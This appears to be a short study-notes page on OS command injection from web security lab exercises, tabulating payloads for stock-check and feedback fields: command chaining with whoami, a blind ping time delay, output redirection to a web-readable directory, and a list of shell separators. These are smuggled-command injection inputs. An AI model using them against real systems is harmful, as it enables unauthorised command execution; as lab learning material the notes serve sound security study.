# OS command injection

[< Back to all topics](../README.md)

## Payloads

| Lab | Context / sink | Payload | Why it works |
|-----|----------------|---------|--------------|
| Simple case | stock check `storeId`/`productId` | `1&echo abc&` or `\| whoami` | Shell metacharacter chains your command onto the intended one |
| Blind with time delays | feedback `email` field | `\|\| ping -c 10 127.0.0.1 \|\|` | No output, so a 10s delay confirms execution |
| Blind with output redirection | feedback field | `& whoami > /var/www/images/output.txt &` then `GET /image?filename=output.txt` | Write output to a web-readable dir, then fetch it |

## Notes

- Separators to try: `;` `&` `&&` `\|` `\|\|` and backticks / `$(...)`.
- Blind: prove execution with a delay (`ping`/`sleep`), then upgrade to output redirection or OOB.
